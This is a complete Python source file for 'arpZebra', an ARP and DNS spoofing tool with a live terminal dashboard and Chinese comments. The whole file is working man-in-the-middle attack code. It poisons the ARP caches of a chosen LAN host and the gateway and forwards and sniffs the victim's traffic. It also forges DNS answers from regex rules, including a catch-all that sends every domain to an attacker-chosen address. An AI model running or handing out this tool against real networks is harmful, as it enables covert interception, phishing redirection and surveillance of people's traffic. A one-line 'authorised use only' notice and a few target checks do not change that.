#!/usr/bin/env python3
"""
arpZebra - ARP + DNS 欺骗工具（带实时界面）

用法:
  sudo arzebra scan  [网卡]                          扫描局域网
  sudo arzebra start [网卡] <目标IP>                  只做 ARP 欺骗
  sudo arzebra start [网卡] <目标IP> -c dns.yaml      ARP + DNS 欺骗
  sudo arzebra stop                                  停止并恢复
  sudo arzebra status                                查看状态

DNS 配置 (YAML):
  dns:
    - match: ".*\\.baidu\\.com"
      address: 172.20.192.250
    - match: ".*"
      address: 172.20.192.250

说明:
  - 只在授权环境使用
  - Ctrl+C 会自动恢复 ARP 表
  - 内置 4 道安全校验（禁止网关/本机/广播/网段）
"""

import argparse
import atexit
import json
import os
import re
import signal
import subprocess
import sys
import threading
import time

from scapy.all import (
    ARP, Ether, IP, UDP, DNS, DNSRR, DNSQR, srp, sendp, sniff,
    get_if_hwaddr, get_if_addr,
)
from rich.console import Console
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

STATE_FILE = "/run/arzebra.json"
LOG_FILE = "/var/log/arzebra.log"
console = Console()


# ---------- 基础工具 ----------

def run_cmd(cmd):
    try:
        return subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT,
                                       timeout=10).decode(errors="replace").strip()
    except Exception:
        return ""


def default_iface():
    for line in run_cmd("ip route show default").splitlines():
        parts = line.split()
        if "dev" in parts:
            return parts[parts.index("dev") + 1]
    return None


def default_gateway():
    for line in run_cmd("ip route show default").splitlines():
        parts = line.split()
        if "via" in parts:
            return parts[parts.index("via") + 1]
    return None


def iface_net(iface):
    out = run_cmd(f"ip -o -4 addr show dev {iface}")
    for line in out.splitlines():
        parts = line.split()
        if "inet" in parts:
            cidr = parts[parts.index("inet") + 1]
            ip, plen = cidr.split("/")
            return ip, int(plen)
    return None, None


def enable_forward():
    subprocess.run("sysctl -w net.ipv4.ip_forward=1", shell=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def disable_forward():
    subprocess.run("sysctl -w net.ipv4.ip_forward=0", shell=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def log(msg):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass


VENDOR_MAP = {
    "F8-53-29": "Huawei", "00-50-56": "VMware", "00-0C-29": "VMware",
    "9C-C7-D3": "Apple", "90-65-84": "Apple", "A4-50-46": "Apple",
    "8C-85-90": "Apple", "68-7D-00": "Cisco", "24-4B-FE": "Xiaomi",
    "64-09-80": "Xiaomi", "74-AC-B9": "Oppo", "38-BC-01": "Vivo",
    "D0-8A-F5": "Samsung", "58-44-98": "Samsung", "FC-A1-3E": "Realtek",
    "50-8F-4C": "Xiaomi", "44-8A-5B": "Intel", "B4-EF-FA": "Intel",
    "54-EE-75": "Intel", "E8-E3-95": "Intel", "B0-7B-25": "Intel",
    "DC-A6-32": "RaspberryPi", "B8-27-EB": "RaspberryPi",
}


def vendor_lookup(mac):
    return VENDOR_MAP.get(mac[:8].upper().replace(":", "-"), "unknown")


# ---------- DNS 规则 ----------

class DnsRules:
    def __init__(self):
        self.rules = []      # [(compiled_regex, fake_ip, raw_pattern)]

    def load_yaml(self, path):
        """极简 YAML 解析（避免依赖 pyyaml）：只支持 dns: 下的 - match/address"""
        self.rules = []
        try:
            with open(path, encoding="utf-8") as f:
                lines = f.readlines()
        except Exception as e:
            console.print(f"[red]读取 {path} 失败: {e}[/red]")
            return False

        cur = {}
        for raw in lines:
            line = raw.rstrip()
            if not line.strip() or line.strip().startswith("#"):
                continue
            s = line.strip()
            if s.startswith("- "):
                if cur.get("match") and cur.get("address"):
                    self._add(cur["match"], cur["address"])
                cur = {}
                s = s[2:].strip()
                if ":" in s:
                    k, v = s.split(":", 1)
                    cur[k.strip()] = v.strip().strip('"').strip("'")
            elif ":" in s:
                k, v = s.split(":", 1)
                k, v = k.strip(), v.strip().strip('"').strip("'")
                if k in ("match", "domain", "address", "ip"):
                    if k in ("domain",):
                        k = "match"
                    if k in ("ip",):
                        k = "address"
                    cur[k] = v
        if cur.get("match") and cur.get("address"):
            self._add(cur["match"], cur["address"])
        return len(self.rules) > 0

    def _add(self, pattern, address):
        try:
            self.rules.append((re.compile(pattern), address, pattern))
        except re.error as e:
            console.print(f"[red]正则错误 {pattern}: {e}[/red]")

    def match(self, qname):
        for rx, addr, _p in self.rules:
            if rx.search(qname):
                return addr, _p
        return None, None

    def __len__(self):
        return len(self.rules)


# ---------- 核心 ----------

class ArpZebra:
    def __init__(self, iface, target_ip, gateway_ip, dns_rules=None):
        self.iface = iface
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.my_mac = get_if_hwaddr(iface)
        self.my_ip = get_if_addr(iface)
        self.target_mac = None
        self.gateway_mac = None
        self.dns_rules = dns_rules or DnsRules()

        self.running = False
        self.arp_tx = 0
        self.rx = 0
        self.bytes_out = 0
        self.bytes_in = 0
        self.dns_seen = []          # [(time, qname)]
        self.dns_spoofed = 0
        self.dns_rule_hits = {}     # pattern -> count
        self.last_error = ""
        self.start_time = 0
        self._lock = threading.Lock()

    # --- MAC 解析 ---
    def resolve(self, ip, retries=3):
        for _ in range(retries):
            ans, _u = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                iface=self.iface, timeout=2, verbose=0,
            )
            for _s, r in ans:
                return r.hwsrc
            time.sleep(0.4)
        return None

    # --- ARP 欺骗 ---
    def _spoof_loop(self):
        while self.running:
            try:
                p1 = Ether(dst=self.target_mac) / ARP(
                    op=2, psrc=self.gateway_ip, hwsrc=self.my_mac,
                    pdst=self.target_ip, hwdst=self.target_mac)
                p2 = Ether(dst=self.gateway_mac) / ARP(
                    op=2, psrc=self.target_ip, hwsrc=self.my_mac,
                    pdst=self.gateway_ip, hwdst=self.gateway_mac)
                sendp([p1, p2], iface=self.iface, verbose=0)
                with self._lock:
                    self.arp_tx += 2
            except Exception as e:
                self.last_error = str(e)[:60]
            time.sleep(1.5)

    # --- DNS 伪造 ---
    def _dns_reply(self, pkt, qname, fake_ip):
        try:
            resp = (
                Ether(src=pkt[Ether].dst, dst=pkt[Ether].src) /
                IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1,
                    qd=pkt[DNS].qd,
                    an=DNSRR(rrname=qname, type="A", ttl=30, rdata=fake_ip))
            )
            sendp(resp, iface=self.iface, verbose=0)
            with self._lock:
                self.dns_spoofed += 1
            log(f"DNS_SPOOF {qname} -> {fake_ip}")
        except Exception as e:
            self.last_error = f"dns: {str(e)[:40]}"

    # --- 抓包 ---
    def _sniff_loop(self):
        def handle(pkt):
            if not self.running:
                return
            try:
                if IP not in pkt:
                    return
                src, dst = pkt[IP].src, pkt[IP].dst
                size = len(pkt)
                with self._lock:
                    if src == self.target_ip:
                        self.bytes_out += size
                    elif dst == self.target_ip:
                        self.bytes_in += size
                    self.rx += 1

                # DNS 查询拦截
                if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                    try:
                        qname = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                    except Exception:
                        return
                    with self._lock:
                        self.dns_seen.append((time.strftime("%H:%M:%S"), qname))
                        if len(self.dns_seen) > 300:
                            self.dns_seen = self.dns_seen[-300:]

                    fake_ip, pattern = self.dns_rules.match(qname)
                    if fake_ip:
                        self._dns_reply(pkt, pkt[DNS].qd.qname, fake_ip)
                        with self._lock:
                            self.dns_rule_hits[pattern] = self.dns_rule_hits.get(pattern, 0) + 1
            except Exception:
                pass

        try:
            sniff(iface=self.iface, filter=f"host {self.target_ip}",
                  prn=handle, store=False, timeout=7200)
        except Exception as e:
            self.last_error = f"sniff: {str(e)[:50]}"

    # --- 启动 ---
    def start(self):
        console.print("[yellow]解析 MAC 地址...[/yellow]")
        self.target_mac = self.resolve(self.target_ip)
        if not self.target_mac:
            console.print(f"[red]✗ 无法解析目标 {self.target_ip} 的 MAC[/red]")
            console.print("[dim]可能: 目标离线 / 不在同一广播域 / 有隔离[/dim]")
            return False
        self.gateway_mac = self.resolve(self.gateway_ip)
        if not self.gateway_mac:
            console.print(f"[red]✗ 无法解析网关 {self.gateway_ip} 的 MAC[/red]")
            return False

        console.print(f"[green]目标 MAC:[/green] {self.target_mac} ({vendor_lookup(self.target_mac)})")
        console.print(f"[green]网关 MAC:[/green] {self.gateway_mac} ({vendor_lookup(self.gateway_mac)})")
        if len(self.dns_rules):
            console.print(f"[green]DNS 规则:[/green] {len(self.dns_rules)} 条")
            for _rx, addr, pat in self.dns_rules.rules:
                console.print(f"  [dim]{pat}[/dim] → [cyan]{addr}[/cyan]")
        else:
            console.print("[dim]未配置 DNS 规则（只做 ARP 欺骗）[/dim]")

        enable_forward()
        self.running = True
        self.start_time = time.time()

        threading.Thread(target=self._spoof_loop, daemon=True).start()
        threading.Thread(target=self._sniff_loop, daemon=True).start()

        try:
            with open(STATE_FILE, "w") as f:
                json.dump({
                    "pid": os.getpid(), "iface": self.iface,
                    "target_ip": self.target_ip, "target_mac": self.target_mac,
                    "gateway_ip": self.gateway_ip, "gateway_mac": self.gateway_mac,
                    "my_mac": self.my_mac,
                }, f)
        except Exception:
            pass
        log(f"START iface={self.iface} target={self.target_ip} gw={self.gateway_ip} dns_rules={len(self.dns_rules)}")
        return True

    # --- 恢复 ---
    def restore(self, rounds=5):
        if not self.target_mac or not self.gateway_mac:
            return
        try:
            p1 = Ether(dst=self.target_mac) / ARP(
                op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac,
                pdst=self.target_ip, hwdst=self.target_mac)
            p2 = Ether(dst=self.gateway_mac) / ARP(
                op=2, psrc=self.target_ip, hwsrc=self.target_mac,
                pdst=self.gateway_ip, hwdst=self.gateway_mac)
            for _ in range(rounds):
                sendp([p1, p2], iface=self.iface, verbose=0)
                time.sleep(0.25)
            log(f"RESTORE target={self.target_ip}")
        except Exception as e:
            log(f"RESTORE_FAIL {e}")
        disable_forward()

    # --- 界面 ---
    def render(self):
        layout = Layout()
        layout.split_column(
            Layout(name="head", size=7),
            Layout(name="body", size=9),
            Layout(name="dns"),
        )

        el = int(time.time() - self.start_time) if self.start_time else 0
        h, m, s = el // 3600, (el % 3600) // 60, el % 60

        head = Table.grid(padding=(0, 2))
        head.add_column(style="bold cyan")
        head.add_column()
        head.add_row("网卡", f"{self.iface} ({self.my_ip})")
        head.add_row("目标", f"[bold yellow]{self.target_ip}[/bold yellow]  {self.target_mac}  ({vendor_lookup(self.target_mac)})")
        head.add_row("网关", f"{self.gateway_ip}  {self.gateway_mac}")
        head.add_row("DNS", f"规则 {len(self.dns_rules)} 条 | 已伪造 [bold green]{self.dns_spoofed}[/bold green] 次")
        head.add_row("状态", f"[bold green]运行中[/bold green]  {h:02d}:{m:02d}:{s:02d}")
        layout["head"].update(Panel(head, title="arpZebra", border_style="green"))

        st = Table(show_header=True, header_style="bold magenta", expand=True)
        st.add_column("指标", style="dim")
        st.add_column("数值", justify="right")
        st.add_row("发送 ARP 包", str(self.arp_tx))
        st.add_row("捕获数据包", str(self.rx))
        st.add_row("目标发出", f"{self.bytes_out/1024:.1f} KB")
        st.add_row("目标接收", f"{self.bytes_in/1024:.1f} KB")
        st.add_row("DNS 查询", str(len(self.dns_seen)))
        st.add_row("DNS 伪造", f"[green]{self.dns_spoofed}[/green]")
        if self.last_error:
            st.add_row("错误", f"[red]{self.last_error}[/red]")
        layout["body"].update(Panel(st, title="统计", border_style="cyan"))

        tbl = Table(show_header=True, header_style="bold blue", expand=True)
        tbl.add_column("时间", width=10)
        tbl.add_column("域名", ratio=3)
        tbl.add_column("处理", width=22)
        with self._lock:
            recent = list(self.dns_seen[-9:])
        if recent:
            for t, name in reversed(recent):
                fake, _pat = self.dns_rules.match(name)
                if fake:
                    mark = f"[green]→ {fake}[/green]"
                else:
                    mark = "[dim]放行[/dim]"
                tbl.add_row(t, name, mark)
        else:
            tbl.add_row("--", "[dim]等待 DNS 查询...[/dim]", "")
        layout["dns"].update(Panel(tbl, title="实时 DNS", border_style="blue"))
        return layout


# ---------- 子命令 ----------

def cmd_scan(args):
    iface = args.iface or default_iface()
    ip, _plen = iface_net(iface)
    if not ip:
        console.print(f"[red]{iface} 没有 IPv4[/red]")
        return
    prefix = ".".join(ip.split(".")[:3])
    target = f"{prefix}.0/24"
    console.print(f"[yellow]扫描 {target} on {iface} ...[/yellow]")

    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target),
                 iface=iface, timeout=3, verbose=0)

    tbl = Table(title=f"局域网设备 ({len(ans)})", header_style="bold cyan")
    tbl.add_column("#", width=3)
    tbl.add_column("IP", style="yellow")
    tbl.add_column("MAC")
    tbl.add_column("厂商")
    tbl.add_column("备注", style="dim")
    gw = default_gateway()
    for i, (_s, r) in enumerate(sorted(ans, key=lambda x: x[1].psrc), 1):
        note = "本机" if r.psrc == ip else ("网关" if r.psrc == gw else "")
        tbl.add_row(str(i), r.psrc, r.hwsrc, vendor_lookup(r.hwsrc), note)
    console.print(tbl)


def cmd_start(args):
    if os.geteuid() != 0:
        console.print("[red]需要 root[/red]")
        return
    iface = args.iface or default_iface()
    target = args.target
    gateway = args.gateway or default_gateway()
    if not gateway:
        console.print("[red]找不到网关[/red]")
        return
    my_ip = get_if_addr(iface)

    if target == gateway:
        console.print("[red]✗ 禁止: 目标是网关[/red]"); return
    if target == my_ip:
        console.print("[red]✗ 禁止: 目标是本机[/red]"); return
    if target.endswith(".255") or target.endswith(".0"):
        console.print("[red]✗ 禁止: 广播/网络地址[/red]"); return
    if "/" in target:
        console.print("[red]✗ 禁止: 不支持网段[/red]"); return

    rules = DnsRules()
    if args.dns_config:
        if not rules.load_yaml(args.dns_config):
            console.print("[yellow]警告: DNS 规则为空，只做 ARP 欺骗[/yellow]")

    console.print(Panel.fit(
        f"[bold]目标:[/bold] {target}\n[bold]网关:[/bold] {gateway}\n"
        f"[bold]网卡:[/bold] {iface} ({my_ip})\n"
        f"[bold]DNS:[/bold] {len(rules)} 条规则\n\n"
        "[dim]Ctrl+C 停止并自动恢复[/dim]",
        title="确认", border_style="yellow"))

    z = ArpZebra(iface, target, gateway, rules)
    if not z.start():
        return

    cleaned = {"v": False}

    def do_cleanup():
        if cleaned["v"]:
            return
        cleaned["v"] = True
        z.running = False
        try:
            z.restore()
        except Exception:
            pass
        try:
            os.remove(STATE_FILE)
        except Exception:
            pass
        try:
            sys.stdout.write("\033[?25h"); sys.stdout.flush()
        except Exception:
            pass

    def on_sig(_s, _f):
        do_cleanup()
        sys.stderr.write("\n[arzebra] ARP 表已恢复，退出\n")
        os._exit(0)

    for sg in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        signal.signal(sg, on_sig)
    atexit.register(do_cleanup)

    try:
        with Live(z.render(), refresh_per_second=4, screen=True) as live:
            while z.running:
                time.sleep(0.25)
                live.update(z.render())
    except KeyboardInterrupt:
        pass
    finally:
        do_cleanup()
        console.print("[green]✓ 已恢复 ARP 表[/green]")


def cmd_stop(_args):
    if os.geteuid() != 0:
        console.print("[red]需要 root[/red]"); return
    try:
        with open(STATE_FILE) as f:
            st = json.load(f)
    except Exception:
        console.print("[yellow]没有运行中的任务[/yellow]"); return

    tm, gm, ifc = st["target_mac"], st["gateway_mac"], st["iface"]
    p1 = Ether(dst=tm) / ARP(op=2, psrc=st["gateway_ip"], hwsrc=gm,
                             pdst=st["target_ip"], hwdst=tm)
    p2 = Ether(dst=gm) / ARP(op=2, psrc=st["target_ip"], hwsrc=tm,
                             pdst=st["gateway_ip"], hwdst=gm)
    for _ in range(5):
        sendp([p1, p2], iface=ifc, verbose=0)
        time.sleep(0.25)
    disable_forward()
    try:
        os.kill(st.get("pid"), signal.SIGTERM)
    except Exception:
        pass
    try:
        os.remove(STATE_FILE)
    except Exception:
        pass
    console.print("[green]✓ 已停止并恢复[/green]")


def cmd_status(_args):
    try:
        with open(STATE_FILE) as f:
            st = json.load(f)
        t = Table(title="运行中", header_style="bold green")
        for k, v in st.items():
            t.add_row(k, str(v))
        console.print(t)
    except Exception:
        console.print("[dim]没有运行中的任务[/dim]")


def main():
    p = argparse.ArgumentParser(prog="arzebra", description="ARP + DNS 欺骗工具")
    sub = p.add_subparsers(dest="cmd")

    s1 = sub.add_parser("scan", help="扫描局域网")
    s1.add_argument("iface", nargs="?")
    s1.set_defaults(func=cmd_scan)

    s2 = sub.add_parser("start", help="开始欺骗")
    s2.add_argument("iface", nargs="?")
    s2.add_argument("target", nargs="?")
    s2.add_argument("--gateway", "-g")
    s2.add_argument("--dns-config", "-c")
    s2.set_defaults(func=cmd_start)

    s3 = sub.add_parser("stop", help="停止并恢复")
    s3.set_defaults(func=cmd_stop)

    s4 = sub.add_parser("status", help="查看状态")
    s4.set_defaults(func=cmd_status)

    args = p.parse_args()
    if args.cmd == "start" and args.target is None and args.iface:
        args.target = args.iface
        args.iface = None
    if not getattr(args, "func", None):
        p.print_help(); return
    args.func(args)


if __name__ == "__main__":
    main()
